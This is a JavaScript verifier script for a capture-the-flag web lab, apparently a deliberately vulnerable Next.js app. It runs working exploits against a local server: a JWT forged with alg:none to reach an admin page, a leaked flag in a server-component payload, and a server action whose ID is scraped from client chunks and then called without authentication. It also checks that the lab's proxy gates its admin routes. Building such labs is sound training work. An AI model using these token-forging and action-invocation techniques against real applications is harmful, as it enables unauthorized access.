// verify.mjs
//
// End-to-end verifier for the Archivist's Vault CTF.
// Runs each exploit against a live dev server and asserts the flag is captured.
//
// Usage:
//   Terminal 1:  npm run dev
//   Terminal 2:  node verify.mjs
//
// Exit code 0 = all flags captured, all negative checks passed.
// Exit code 1 = something regressed.

import { createHmac } from "node:crypto";

const BASE = process.env.BASE_URL ?? "http://[::1]:3737";
const JWT_SECRET = "archivist-internal-dev-secret-v1";

// ---- helpers -----------------------------------------------------------

const b64url = (s) =>
  Buffer.from(s).toString("base64").replace(/=+$/, "").replace(/\+/g, "-").replace(/\//g, "_");

function signHS256(payload) {
  const now = Math.floor(Date.now() / 1000);
  const full = { ...payload, iat: now, exp: now + 3600 };
  const h = b64url(JSON.stringify({ alg: "HS256", typ: "JWT" }));
  const p = b64url(JSON.stringify(full));
  const sig = createHmac("sha256", JWT_SECRET)
    .update(`${h}.${p}`)
    .digest("base64")
    .replace(/=+$/, "")
    .replace(/\+/g, "-")
    .replace(/\//g, "_");
  return `${h}.${p}.${sig}`;
}

function signNone(payload) {
  const now = Math.floor(Date.now() / 1000);
  const full = { ...payload, iat: now, exp: now + 3600 };
  const h = b64url(JSON.stringify({ alg: "none", typ: "JWT" }));
  const p = b64url(JSON.stringify(full));
  return `${h}.${p}.`;
}

const results = [];
function check(name, ok, detail = "") {
  results.push({ name, ok, detail });
  const tag = ok ? "\x1b[32m  PASS\x1b[0m" : "\x1b[31m  FAIL\x1b[0m";
  console.log(`${tag}  ${name}${detail ? `  \x1b[2m${detail}\x1b[0m` : ""}`);
}

async function fetchText(url, opts = {}) {
  const res = await fetch(url, { redirect: "manual", ...opts });
  const body = await res.text();
  return { status: res.status, body, headers: res.headers };
}

// ---- main --------------------------------------------------------------

console.log(`\n\x1b[1mArchivist's Vault — verifier\x1b[0m`);
console.log(`target: ${BASE}\n`);

// Preflight
try {
  const pre = await fetchText(`${BASE}/`);
  check("server reachable", pre.status === 200, `got ${pre.status}`);
  if (pre.status !== 200) {
    console.error("\nServer not reachable. Start it with `npm run dev`.");
    process.exit(1);
  }
} catch (e) {
  console.error(`\nCannot reach ${BASE}: ${e.message}`);
  console.error("Start the server with `npm run dev`.");
  process.exit(1);
}

// ---- FLAG 1: RSC payload leak ------------------------------------------
console.log(`\n\x1b[1mFlag 1\x1b[0m — RSC payload leak (unrendered client-component prop)`);
{
  const userJwt = signHS256({ sub: "demo", role: "user" });
  const { status, body } = await fetchText(`${BASE}/dashboard`, {
    headers: { Cookie: `av_session=${userJwt}` },
  });
  check("authenticated dashboard loads", status === 200, `status ${status}`);
  const m = body.match(/FLAG\{rsc[^}]+\}/);
  check("flag present in serialized Flight stream", !!m, m ? m[0] : "no match");
}

// ---- FLAG 2: JWT alg:none bypass ---------------------------------------
console.log(`\n\x1b[1mFlag 2\x1b[0m — JWT alg:none bypass`);
{
  const fakeAdmin = signNone({ sub: "attacker", role: "admin" });
  const { status, body } = await fetchText(`${BASE}/admin`, {
    headers: { Cookie: `av_session=${fakeAdmin}` },
  });
  check("forged admin cookie bypasses proxy", status === 200, `status ${status}`);
  const m = body.match(/FLAG\{n0n3[^}]+\}/);
  check("flag visible on admin page", !!m, m ? m[0] : "no match");
}

// ---- FLAG 3: server action invoked across the proxy boundary -----------
console.log(`\n\x1b[1mFlag 3\x1b[0m — server action invoked at a path the proxy does not match`);
{
  // Step 1: fetch /login, collect every JS chunk it references, then grep
  // each chunk for the action-registration metadata emitted by Turbopack.
  // This is the same path an attacker takes with DevTools open.
  const { body: loginHtml } = await fetchText(`${BASE}/login`);
  const chunkPaths = [...new Set((loginHtml.match(/\/_next\/static\/[^"]+\.js/g) ?? []))];

  let actionId = null;
  for (const path of chunkPaths) {
    const { body } = await fetchText(`${BASE}${path}`);
    const m = body.match(/"([a-f0-9]{40,})":"revealVaultContents"/);
    if (m) {
      actionId = m[1];
      break;
    }
  }

  check(
    "revealVaultContents action ID discoverable via client chunks",
    !!actionId,
    actionId ?? "not found in any chunk reachable from /login"
  );

  if (!actionId) {
    console.log("\n\x1b[31mCannot continue flag 3 without the action ID.\x1b[0m");
  } else {
    // Step 2: invoke it at /login with no auth at all
    const res = await fetch(`${BASE}/login`, {
      method: "POST",
      redirect: "manual",
      headers: {
        "Accept": "text/x-component",
        "Content-Type": "text/plain;charset=UTF-8",
        "Next-Action": actionId,
        "Origin": BASE,
      },
      body: "[]",
    });
    const body = await res.text();
    check("action invoked without auth", res.status === 200, `status ${res.status}`);
    const m = body.match(/FLAG\{pr0xy[^}]+\}/);
    check("flag returned in action response", !!m, m ? m[0] : "no match");
  }
}

// ---- NEGATIVE CHECKS ---------------------------------------------------
console.log(`\n\x1b[1mNegative checks\x1b[0m — the proxy must actually gate the admin surface`);
{
  // Anonymous /admin
  const a = await fetchText(`${BASE}/admin`);
  check("/admin anonymous → redirect", a.status === 307 || a.status === 308, `status ${a.status}`);

  // User-role /admin
  const userJwt = signHS256({ sub: "demo", role: "user" });
  const b = await fetchText(`${BASE}/admin`, { headers: { Cookie: `av_session=${userJwt}` } });
  check("/admin user-role → redirect", b.status === 307 || b.status === 308, `status ${b.status}`);

  // Cross-boundary POST of the admin action AT the admin URL without auth must be blocked
  const c = await fetch(`${BASE}/admin`, {
    method: "POST",
    redirect: "manual",
    headers: {
      "Accept": "text/x-component",
      "Content-Type": "text/plain;charset=UTF-8",
      "Next-Action": "004bc08e6e97e5f9196cffbc0dbc7af765c154978d",
      "Origin": BASE,
    },
    body: "[]",
  });
  const cBody = await c.text();
  check(
    "POST admin action AT /admin without cookie is gated",
    !/FLAG\{pr0xy/.test(cBody),
    `status ${c.status}`
  );

  // Anonymous /dashboard
  const d = await fetchText(`${BASE}/dashboard`);
  check("/dashboard anonymous → redirect, no leak", d.status === 307 && !/FLAG\{/.test(d.body));
}

// ---- summary -----------------------------------------------------------
const failed = results.filter((r) => !r.ok);
console.log(`\n\x1b[1m${results.length - failed.length}/${results.length} checks passed\x1b[0m`);
if (failed.length) {
  console.log(`\n\x1b[31mFailed:\x1b[0m`);
  for (const f of failed) console.log(`  - ${f.name}: ${f.detail}`);
  process.exit(1);
} else {
  console.log(`\x1b[32mAll flags captured and all guards hold.\x1b[0m\n`);
}
